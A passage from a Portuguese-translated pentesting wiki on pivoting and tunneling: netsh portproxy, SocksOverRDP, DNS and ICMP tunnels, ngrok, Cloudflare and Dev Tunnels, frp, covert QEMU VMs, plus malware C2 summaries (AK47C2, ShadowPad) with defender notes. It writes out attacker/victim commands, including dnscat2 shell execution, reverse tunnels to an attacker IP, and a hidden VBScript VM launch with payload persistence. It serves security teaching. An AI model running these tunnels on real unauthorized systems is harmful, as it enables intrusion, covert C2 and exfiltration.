### <span class="translation-source-anchor" id="port2port-3"></span>Porta a porta

Use um contexto com as permissões exigidas pelo host ao criar ou alterar regras persistentes de `portproxy`. A Microsoft documenta os formatos v4tov4 de adição, exibição e exclusão usados abaixo: `v4tov4`.<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### <span class="translation-source-anchor" id="deploying-portproxy-through-a-scheduled-task"></span>Implantação de `portproxy` por meio de uma tarefa agendada

Quando há credenciais administrativas disponíveis, a execução remota do Agendador de Tarefas pode instalar uma regra de encaminhamento nativa sem carregar um relay dedicado. Por exemplo, [o `atexec` do Impacket](../windows-hardening/lateral-movement/atexec.md) pode fazer um pivô escutar na porta TCP/443 e retransmitir a conexão para um serviço SMB interno.<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

A regra é persistente; portanto, liste-a com `netsh interface portproxy show v4tov4` e remova-a explicitamente após os testes. Lembre-se de que `portproxy` fornece apenas encaminhamento; o firewall do host também precisa permitir a porta de escuta.<sup>[[24]](#references)</sup>

## <span class="translation-source-anchor" id="source-gated-port-camouflage-with-windivert"></span>Camuflagem de porta condicionada à origem com WinDivert

Com acesso administrativo para carregar um driver de pacotes, um implante do Windows pode manter seu listener em uma porta local alta enquanto apresenta a porta de um serviço existente a um controlador selecionado. No projeto WinDivert relatado, o filtro de entrada correspondia **tanto** à porta TCP de destino pública quanto a um IP de origem configurado, reescrevia o destino para o listener local do backdoor e reescrevia as portas de origem de saída para a porta do serviço público. Ao contrário de `netsh portproxy` ou de um [redirecionamento do PortBender](../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md) genérico, esse filtro deixa a porta pública disponível para o serviço legítimo para outros endereços de origem.<sup>[[68]](#references)</sup>

O implante verificava se as conexões redirecionadas continham `0x11223344`; somente as sessões correspondentes chegavam ao processamento de comandos. Encaminhava as sessões não correspondentes para o serviço real em `127.0.0.1:<external_port>`, por isso um acionamento incorreto não precisa interromper o serviço. Este padrão requer o driver, um listener interno, filtragem de origem, reescrita **bidirecional** de portas e um caminho de fallback funcional; reescrever apenas os pacotes de entrada não preservaria a porta externa esperada nas respostas.<sup>[[68]](#references)</sup>

## <span class="translation-source-anchor" id="socksoverrdp--proxifier"></span>SocksOverRDP e Proxifier

É necessário ter **acesso RDP ao sistema**.\
Baixar:

O SocksOverRDP usa canais virtuais dinâmicos da Área de Trabalho Remota para transportar uma conexão SOCKS5 por uma sessão RDP existente; o plug-in do cliente escuta em `127.0.0.1:1080`, enquanto o componente do servidor é executado no destino RDP.<sup>[[25]](#references)</sup>

1. [Binários x64 do SocksOverRDP](https://github.com/nccgroup/SocksOverRDP/releases) - Esta ferramenta usa `Dynamic Virtual Channels` (`DVC`) do recurso Serviços de Área de Trabalho Remota do Windows. O DVC é responsável por **encapsular pacotes pela conexão RDP**.
2. [Binário portátil do Proxifier](https://www.proxifier.com/download/#win-tab)

No computador cliente, carregue **`SocksOverRDP-Plugin.dll`** assim:

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

Agora podemos **nos conectar** à **vítima** por **RDP** usando **`mstsc.exe`**, e devemos receber um **aviso** informando que o **plugin SocksOverRDP está habilitado** e que ele ficará **escutando** em **127.0.0.1:1080**.

**Conecte-se** via **RDP** e carregue e execute na máquina da vítima o binário `SocksOverRDP-Server.exe`:

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

Agora, confirme na sua máquina (atacante) que a porta 1080 está escutando:

```
netstat -antb | findstr 1080
```

Agora você pode usar o [**Proxifier**](https://www.proxifier.com/) para direcionar o tráfego por essa porta.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="rdp-virtual-channel-hunting"></span>Caça a canais virtuais de RDP

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling) é outro túnel de canal virtual de RDP; o nome padrão do canal é `rdp2tcp`, embora um operador possa escolher um nome diferente.<sup>[[56]](#references)</sup> A criação e o encerramento de canais são registrados em `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational` como IDs de evento **132** e **148**. Procure por `rdp2tcp` e nomes de canais raros/aleatórios e compare-os com canais esperados, como `XPSRD`, `cliprdr` e `Microsoft::Windows::RDS::DisplayControl`.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="proxify-windows-gui-apps"></span>Direcionar por proxy aplicativos de interface gráfica do Windows

Você pode fazer com que aplicativos de interface gráfica do Windows naveguem por um proxy usando o [**Proxifier**](https://www.proxifier.com/).<sup>[[26]](#references)</sup>\
Em **Profile -> Proxy Servers** , adicione o IP e a porta do servidor SOCKS.\
Em **Profile -> Proxification Rules** , adicione o nome do programa a ser direcionado pelo proxy e as conexões com os IPs que deseja direcionar; as regras do Proxifier podem corresponder a aplicativos, hosts de destino e portas.<sup>[[27]](#references)</sup>

## <span class="translation-source-anchor" id="tunnel-through-an-ntlm-proxy"></span>Criar um túnel por meio de um proxy NTLM

A ferramenta mencionada anteriormente, **Rpivot**, pode retransmitir conexões por meio de um proxy com autenticação NTLM. O **OpenVPN** também pode rotear por um proxy desse tipo quando configurado com um arquivo de autenticação e o método NTLMv2; isso é atravessamento de proxy, não uma forma de contornar a autenticação do proxy.<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

O Cntlm autentica-se em proxies NTLM upstream, expõe listeners locais e pode mapear uma porta de túnel local para um serviço de destino; os clientes podem então usar essa porta local.<sup>[[29]](#references)</sup>\
Por exemplo, essa porta encaminhada 443

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

Agora, se você configurar, por exemplo, o serviço **SSH** da vítima para escutar na porta 443, poderá se conectar a ele pela porta 2222 do atacante.<sup>[[29]](#references)</sup>\
Você também pode usar um **meterpreter** que se conecta a localhost:443 enquanto o atacante escuta na porta 2222.<sup>[[29]](#references)</sup>

## YARP

YARP (Yet Another Reverse Proxy) é um kit de ferramentas de proxy reverso .NET da Microsoft. Você pode encontrá-lo aqui: [https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy).<sup>[[30]](#references)</sup>

## <span class="translation-source-anchor" id="dns-tunneling"></span>Tunelamento DNS

### <span class="translation-source-anchor" id="iodine"></span>Iodo

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

O Iodine cria um túnel IPv4 por meio de consultas DNS e usa interfaces TUN; a configuração documentada exige os privilégios necessários para criar essas interfaces em ambas as extremidades.<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

O transporte DNS tem mais sobrecarga do que o TCP direto e costuma ser lento; você pode criar uma conexão SSH compactada por esse túnel usando:<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**Baixe aqui**](https://github.com/iagox86/dnscat2).

O Dnscat2 estabelece um canal criptografado de comando e controle por DNS; os comandos de servidor e cliente abaixo seguem o uso documentado.<sup>[[32]](#references)</sup>

Se, em vez disso, você tiver uma captura de **exfiltração DNSCat não criptografada**, consulte [Decodificação de PCAP do DNSCat e recuperação de fluxo](../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/dnscat-exfiltration.md). Esse fluxo de trabalho forense tem pré-requisitos diferentes dos necessários para configurar um túnel criptografado.

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### <span class="translation-source-anchor" id="in-powershell"></span>**No PowerShell**

Você pode usar [**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell) para executar um cliente dnscat2 no PowerShell; o README documenta os parâmetros de `Start-Dnscat2` mostrados abaixo.<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### <span class="translation-source-anchor" id="port-forwarding-with-dnscat"></span>**Encaminhamento de portas com dnscat**

O comando interativo `listen` do Dnscat2 mapeia um listener local para um host e uma porta remotos.<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### <span class="translation-source-anchor" id="change-proxychains-dns"></span>Alterar o DNS do proxychains

O proxychains-ng intercepta conexões TCP vinculadas dinamicamente e não consegue transportar UDP ou ICMP; o proxy de DNS é configurável, portanto, verifique o `proxychains.conf` instalado e o auxiliar de resolução, em vez de presumir que há um resolvedor público fixo. Os scripts legados `proxyresolv` expõem `PROXY_DNS_SERVER` para escolher o resolvedor; use um resolvedor acessível a partir do ponto de pivô quando precisar de nomes internos.<sup>[[34]](#references)[[35]](#references)</sup>

## <span class="translation-source-anchor" id="tunnels-in-go"></span>Túneis em Go

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### <span class="translation-source-anchor" id="custom-dns-txt--http-json-c2-ak47c2"></span>C2 personalizado via DNS TXT / HTTP JSON (AK47C2)

O agente Storm-2603 criou um **C2 de canal duplo ("AK47C2")** que abusa *apenas* do tráfego de saída **DNS** e **HTTP POST sem criptografia** – dois protocolos raramente bloqueados em redes corporativas.<sup>[[2]](#references)</sup>

1. **Modo DNS (AK47DNS)**
   • Gera um SessionID aleatório de 5 caracteres (por exemplo, `H4T14`).  
   • Acrescenta `1` no início para *solicitações de tarefas* ou `2` para *resultados* e concatena campos diferentes (sinalizadores, SessionID, nome do computador).  
   • Cada campo é **criptografado com XOR usando a chave ASCII `VHBD@H`**, codificado em hexadecimal e unido com pontos – terminando, por fim, no domínio controlado pelo atacante:

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • As solicitações usam `DnsQuery()` para registros **TXT** (e, como alternativa, **MG**).  
   • Quando a resposta excede 0xFF bytes, o backdoor **fragmenta** os dados em partes de 63 bytes e insere os marcadores:
     `s<SessionID>t<TOTAL>p<POS>` para que o servidor C2 possa reordená-las.

2. **Modo HTTP (AK47HTTP)**
   • Cria um envelope JSON:
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • O blob inteiro é submetido a XOR com `VHBD@H` → convertido em hexadecimal → enviado no corpo de um **`POST /`** com o cabeçalho `Content-Type: text/plain`.
   • A resposta segue a mesma codificação e o campo `cmd` é executado com `cmd.exe /c <command> 2>&1`.

Notas para a equipe de defesa
• Procure **consultas TXT** incomuns cujo primeiro rótulo seja um longo trecho hexadecimal e que sempre terminem no mesmo domínio raro.  
• Uma chave XOR constante seguida de hexadecimal ASCII é fácil de detectar com YARA: `6?56484244?484` (`VHBD@H` em hexadecimal).  
• Para HTTP, sinalize corpos de solicitações POST text/plain que contenham apenas hexadecimal e tenham um número par de bytes.

{{#note}}
O canal mantém cada rótulo de subdomínio dentro do limite de 63 octetos do DNS, mas a conformidade com o protocolo, por si só, não o torna furtivo; domínios raros, rótulos hexadecimais longos e o volume de consultas continuam sendo indicadores de detecção.<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## <span class="translation-source-anchor" id="icmp-tunneling"></span>Tunelamento ICMP

### Hans

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Hans documenta um túnel IPv4 sobre ICMP que usa um dispositivo TUN e solicitações de eco ICMP; a configuração exige privilégios suficientes para criar a interface.<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**Baixe aqui**](https://github.com/utoni/ptunnel-ng.git).

ptunnel-ng transporta conexões TCP por ICMP e usa as opções `-p`, `-l`, `-r` e `-R` mostradas abaixo para o proxy, o listener local, o host de destino e a porta de destino.<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/) é um agente para disponibilizar serviços de rede locais online por meio de um túnel seguro; sua CLI documenta endpoints HTTP, TCP e de URL de arquivo, e o nome do host do endpoint exibido pode variar de acordo com o endpoint e a conta.<sup>[[39]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>Instalação

- Crie uma conta: https://ngrok.com/signup
- Download do cliente:

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### <span class="translation-source-anchor" id="basic-usages"></span>Usos básicos

**Documentação:** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/).

_O agente também oferece suporte a opções de autenticação e TLS quando necessário.<sup>[[39]](#references)</sup>_

#### <span class="translation-source-anchor" id="tunneling-tcp"></span>Tunelamento TCP

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### <span class="translation-source-anchor" id="exposing-files-with-http"></span>Exposição de arquivos via HTTP

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### <span class="translation-source-anchor" id="sniffing-http-calls"></span>Inspeção de chamadas HTTP

_Útil para XSS, SSRF, SSTI ..._\
O agente autônomo disponibiliza sua interface de inspeção HTTP em `http://127.0.0.1:4040` por padrão; a interface é destinada ao tráfego HTTP.<sup>[[40]](#references)</sup>

#### <span class="translation-source-anchor" id="tunneling-internal-http-service"></span>Tunelamento de serviço HTTP interno

A opção `--host-header=rewrite` reescreve o cabeçalho HTTP `Host` enviado ao servidor upstream para corresponder ao serviço local.<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### <span class="translation-source-anchor" id="ngrokyaml-simple-configuration-example"></span>Exemplo de configuração simples do ngrok.yaml

Este exemplo usa a configuração v2 do agente ngrok; túneis nomeados usam `proto` e `addr` e são iniciados com `ngrok start`.<sup>[[42]](#references)</sup> Ele abre 3 túneis:

- 2 TCP
- 1 HTTP com exposição de arquivos estáticos de /tmp/httpbin/

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## <span class="translation-source-anchor" id="microsoft-dev-tunnels"></span>Túneis de Desenvolvimento da Microsoft

O Microsoft Dev Tunnels pode publicar um serviço local baseado em TCP por meio da infraestrutura de retransmissão da Microsoft. A CLI do host cria um túnel de saída, enquanto `devtunnel connect` recria a porta hospedada no cliente; por padrão, os túneis exigem autenticação, a menos que os controles de acesso sejam deliberadamente flexibilizados.<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

Isso pode expor o RDP por meio de `*.devtunnels.ms` sem abrir um novo listener de entrada no perímetro. Também pode ser combinado com um túnel de canal virtual RDP, como `rdp2tcp`, transformando a sessão RDP em um pivô de segunda etapa para tráfego TCP arbitrário.<sup>[[58]](#references)</sup>

Para a detecção, correlacione a execução da CLI do Dev Tunnels com o tráfego DNS/TLS para `*.devtunnels.ms` e eventos inesperados de canal virtual RDP. Um túnel autenticado não é benigno apenas por usar um relay pertencente à Microsoft.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="cloudflared-cloudflare-tunnel"></span>Cloudflared (Túnel da Cloudflare)

O conector `cloudflared` do Cloudflare Tunnel estabelece conexões de saída; aplicativos publicados podem encaminhar HTTP, HTTPS, TCP, SSH e RDP, enquanto os túneis rápidos são destinados ao desenvolvimento HTTP.<sup>[[43]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="quick-tunnel-one-liner"></span>Comando de uma linha para túnel rápido

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### <span class="translation-source-anchor" id="socks5-origin-legacy-mode"></span>Origem SOCKS5 (modo legado)

A flag legada `--socks5` informa ao `cloudflared` que a origem local usa SOCKS5; ela não cria um listener SOCKS5 local. Para um túnel gerenciado, `originRequest.proxyType: socks` configura o tratamento da origem SOCKS5.<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### <span class="translation-source-anchor" id="persistent-tunnels-with-dns"></span>Túneis persistentes com DNS

A configuração de um túnel gerenciado localmente usa as chaves em minúsculas `tunnel`, `credentials-file` e `url`, conforme mostrado abaixo.<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

Inicie o conector:

```bash
cloudflared tunnel run mytunnel
```

O conector estabelece conexões de saída e, por padrão, negocia QUIC com fallback para HTTP/2; não presuma que toda implantação usa TCP/443. Execute-o somente com os privilégios exigidos pela sua implantação.<sup>[[43]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="frp-fast-reverse-proxy"></span>FRP (proxy reverso rápido)

[`frp`](https://github.com/fatedier/frp) é um proxy reverso escrito em Go que oferece suporte a **TCP, UDP, HTTP/S, STCP/SUDP, TCPMUX e XTCP**. O XTCP usa perfuração P2P, cujo sucesso depende do NAT. A partir da **v0.53.0** , ele pode atuar como um **gateway de túnel SSH**, permitindo que um host de destino use o cliente OpenSSH padrão sem um binário `frpc`.<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### <span class="translation-source-anchor" id="classic-reverse-tcp-tunnel"></span>Túnel TCP reverso clássico

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### <span class="translation-source-anchor" id="using-the-new-ssh-gateway-no-frpc-binary"></span>Usando o novo gateway SSH (sem binário frpc)

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

O comando acima publica a porta **8080** da vítima como **attacker_ip:9000** usando o cliente OpenSSH padrão, enquanto o `frps` fornece o gateway.<sup>[[50]](#references)</sup>

## <span class="translation-source-anchor" id="stun-assisted-udp-back-connects"></span>Conexões UDP de retorno assistidas por STUN

Solicitações de vinculação STUN enviadas por um socket UDP podem revelar seu endereço IP e porta reflexivos no servidor, enquanto o tráfego periódico mantém ativa a vinculação NAT. Um servidor STUN público não é um relay para pacotes de controle arbitrários.<sup>[[60]](#references)</sup> Um projeto de conexão de retorno analisado manteve o mesmo socket UDP para um datagrama de controle curto, e então usou uma *conexão TCP de saída separada* para buscar e executar comandos após a chegada do gatilho.<sup>[[59]](#references)</sup>

Para receber o pacote UDP do controlador, um projeto ainda precisa compartilhar o mapeamento com esse controlador e satisfazer a política de filtragem do NAT. A filtragem dependente de endereço ou porta pode aceitar respostas do servidor STUN, mas descartar pacotes de outro endpoint.<sup>[[60]](#references)[[61]](#references)</sup> O caminho de encontro do backdoor analisado não foi verificado, portanto, respostas STUN bem-sucedidas, por si só, não comprovam que o canal de controle esteja acessível.<sup>[[59]](#references)</sup> Para outro protocolo com encontro explícito e fallback para relay, consulte [travessia de NAT de câmeras PPPP](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport).

## <span class="translation-source-anchor" id="covert-vm-based-tunnels-with-qemu"></span>Túneis encobertos baseados em VM com QEMU

A rede em modo de usuário do QEMU não exige privilégios de root ou administrador para a rede virtual, e `-netdev user,hostfwd=...` redireciona conexões TCP, UDP, ou UNIX do host para o convidado.<sup>[[51]](#references)</sup> A TrustedSec documentou uma VM QEMU com Tiny Core e uma tentativa de túnel SSH reverso em um incidente no qual uma EDR focada no host poderia não detectar atividades dentro do convidado.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-one-liner"></span>Comando rápido de uma linha

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• O comando acima inicia um convidado **Tiny Core Linux** com 256 MiB de memória para o convidado e uma imagem de disco qcow2; a imagem de disco não é um disco na RAM.
• A porta **2222/tcp** no host Windows é encaminhada de forma transparente para **22/tcp** dentro do convidado.  
• Do ponto de vista do invasor, o alvo simplesmente expõe a porta 2222; todos os pacotes que chegam até ela são tratados pelo servidor SSH em execução na VM.

### <span class="translation-source-anchor" id="launching-stealthily-through-vbscript"></span>Inicialização discreta por meio de VBScript

A TrustedSec observou inicializações do QEMU acionadas por VBS e imagens do Tiny Core no incidente citado acima.<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

Executar o script com `cscript.exe //B update.vbs` mantém a janela oculta.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="in-guest-persistence"></span>Persistência dentro do convidado

O incidente citado descreve a persistência no convidado Tiny Core sem estado por meio de `/opt/bootlocal.sh` e `/opt/filetool.lst`:<sup>[[1]](#references)</sup>

1. Grave a carga útil em `/opt/123.out`  
2. Acrescente a `/opt/bootlocal.sh`:

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. Adicione `home/tc` e `opt` a `/opt/filetool.lst` para que a carga útil seja empacotada em `mydata.tgz` durante o desligamento.

### <span class="translation-source-anchor" id="telemetry-considerations"></span>Considerações sobre telemetria

• O host ainda expõe o processo QEMU, a imagem qcow2 e qualquer listener encaminhado pelo host.
• Verificações de processos somente no host podem não inspecionar os processos do convidado, mas a virtualização não garante evasão; a telemetria de rede, do QEMU e da imagem ainda pode expor a atividade.<sup>[[1]](#references)[[51]](#references)</sup>

### <span class="translation-source-anchor" id="defender-tips"></span>Dicas de defesa

• Gere alertas para **binários QEMU/VirtualBox/KVM inesperados** em caminhos graváveis pelo usuário.  
• Bloqueie conexões de saída originadas por `qemu-system*.exe`.  
• Procure portas de escuta incomuns (2222, 10022, …) que sejam abertas imediatamente após a inicialização do QEMU.

## <span class="translation-source-anchor" id="iishttpsys-relay-nodes-via-httpaddurl-shadowpad"></span>Nós de retransmissão IIS/HTTP.sys via `HttpAddUrl` (ShadowPad)

A Check Point descreve o módulo IIS do ShadowPad como transformando servidores Web de perímetro comprometidos em nós de backdoor e retransmissão, vinculando prefixos de URL por meio de `HttpAddUrl`.<sup>[[3]](#references)</sup>

O mesmo relatório detalha os padrões, os listeners curinga, a descriptografia de pacotes, as filas de retransmissão e a telemetria de depuração resumidos abaixo.<sup>[[3]](#references)</sup>

* **Padrões de configuração** – se a configuração JSON do módulo omitir valores, ele usará padrões plausíveis do IIS (`Server: Microsoft-IIS/10.0`, `DocumentRoot: C:\inetpub\wwwroot`, `ErrorPage: C:\inetpub\custerr\en-US\404.htm`). Assim, o IIS responde ao tráfego legítimo com a identificação visual correta.
* **Interceptação curinga** – os operadores fornecem uma lista de prefixos de URL separados por ponto e vírgula (curingas no host e no caminho). O módulo chama `HttpAddUrl` para cada entrada, fazendo com que o HTTP.sys encaminhe as solicitações correspondentes ao manipulador malicioso; as solicitações que não correspondem seguem o comportamento normal do IIS.
* **Primeiro pacote criptografado** – os dois primeiros bytes do corpo da solicitação carregam a semente de um PRNG personalizado de 32 bits. Cada byte subsequente é submetido a XOR com o fluxo de chaves gerado antes da análise do protocolo:

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **Orquestração do relay** – o módulo mantém duas listas: “servidores” (nós upstream) e “clientes” (implantes downstream). As entradas são removidas se nenhum sinal de heartbeat chegar em aproximadamente 30 segundos. Quando as duas listas não estão vazias, ele pareia o primeiro servidor íntegro com o primeiro cliente íntegro e simplesmente encaminha os bytes entre os respectivos sockets até que um dos lados se desconecte.
* **Telemetria de depuração** – o registro opcional captura o IP de origem, o IP de destino e o total de bytes encaminhados em cada pareamento. Os investigadores usaram esses rastros para reconstruir a rede mesh do ShadowPad, que se estendia por várias vítimas.

---

## <span class="translation-source-anchor" id="other-tools-to-check"></span>Outras ferramentas para consultar

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Escondidos nas sombras: túneis clandestinos via virtualização QEMU](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [Check Point Research – Antes do ToolShell: explorando as operações anteriores de ransomware do Storm-2603](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research – Por dentro do Ink Dragon: revelando a rede de retransmissão e o funcionamento interno de uma operação ofensiva furtiva](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [README do Evil-WinRM](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Guia de referência do Nmap: contornando restrições de firewall/IDS](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [Manual do ssh do OpenBSD](https://man.openbsd.org/ssh)
- [7] [Manual do sshd_config do OpenBSD](https://man.openbsd.org/sshd_config)
- [8] [Notas de lançamento do OpenSSH 9.6](https://www.openssh.org/txt/release-9.6)
- [9] [README do sshuttle](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit: movimentação lateral no Metasploit](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Documentação do módulo socks_proxy do Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Documentação do módulo autoroute do Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike: proxy SOCKS](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike: encaminhamento reverso de porta](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [README do reGeorg](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [README do Chisel](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Guia de início rápido do Ligolo-ng](https://docs.ligolo.ng/Quickstart/)
- [18] [Listeners do Ligolo-ng](https://docs.ligolo.ng/Listeners/)
- [19] [Localhost do Ligolo-ng](https://docs.ligolo.ng/Localhost/)
- [20] [README do rpivot](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [manual do socat](https://man7.org/linux/man-pages/man1/socat.1.html)
